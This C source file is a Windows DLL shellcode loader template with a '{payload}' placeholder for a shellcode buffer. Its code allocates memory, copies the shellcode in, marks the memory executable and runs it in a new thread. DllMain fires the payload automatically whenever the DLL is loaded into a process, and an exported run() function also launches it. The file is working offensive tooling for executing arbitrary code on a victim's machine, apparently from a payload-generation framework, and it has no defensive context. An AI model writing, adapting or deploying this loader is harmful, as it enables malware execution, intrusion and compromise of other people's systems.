#include <stdlib.h>
#include <windows.h>
#include <stdio.h>

int run_payload() {

    if (AttachConsole(ATTACH_PARENT_PROCESS)) {
        // MinGW-compatible secure stream redirection
        freopen("CONOUT$", "w", stdout);
        freopen("CONOUT$", "w", stderr);
    }    
    printf("Running shellcode...\n");
    {payload}
    SIZE_T bufsize = sizeof(buf);

    // 1. Allocate a private memory block with Read/Write permissions
    LPVOID exec_mem = VirtualAlloc(
        NULL, 
        bufsize, 
        MEM_COMMIT | MEM_RESERVE, 
        PAGE_READWRITE
    );

    if (exec_mem == NULL) {
        printf("Memory allocation failed. Error: %lu\n", GetLastError());
        return 1;
    }

    // 2. Copy the shellcode bytes into the allocated memory
    RtlCopyMemory(exec_mem, buf, bufsize);

    // 3. Change memory permissions to Execute (safer than creating RWX directly)
    DWORD old_protect;
    BOOL protect_success = VirtualProtect(
        exec_mem, 
        bufsize, 
        PAGE_EXECUTE_READ, 
        &old_protect
    );

    if (!protect_success) {
        printf("Memory protection change failed.\n");
        VirtualFree(exec_mem, 0, MEM_RELEASE);
        return 1;
    }

    // 4. Create a thread pointing to the executable memory to run it
    HANDLE hThread = CreateThread(
        NULL, 
        0, 
        (LPTHREAD_START_ROUTINE)exec_mem, 
        NULL, 
        0, 
        NULL
    );

    if (hThread == NULL) {
        printf("Thread creation failed.\n");
        VirtualFree(exec_mem, 0, MEM_RELEASE);
        return 1;
    }

    // 5. Wait for the shellcode execution to complete
    WaitForSingleObject(hThread, INFINITE);

    // Cleanup handles and memory
    CloseHandle(hThread);
    VirtualFree(exec_mem, 0, MEM_RELEASE);

    printf("Shellcode executed successfully.\n");
    fflush(stdout); 
    return 0;    
}

BOOL APIENTRY DllMain(
HANDLE hModule,// Handle to DLL module
DWORD ul_reason_for_call,// Reason for calling function
LPVOID lpReserved ) // Reserved
{
    switch ( ul_reason_for_call )
    {
        case DLL_PROCESS_ATTACH: // A process is loading the DLL.
        run_payload();
        break;
        case DLL_THREAD_ATTACH: // A process is creating a new thread.
        break;
        case DLL_THREAD_DETACH: // A thread exits normally.
        break;
        case DLL_PROCESS_DETACH: // A process unloads the DLL.
        break;
    }
    return TRUE;
}

__declspec(dllexport) void run()
{
    run_payload();
}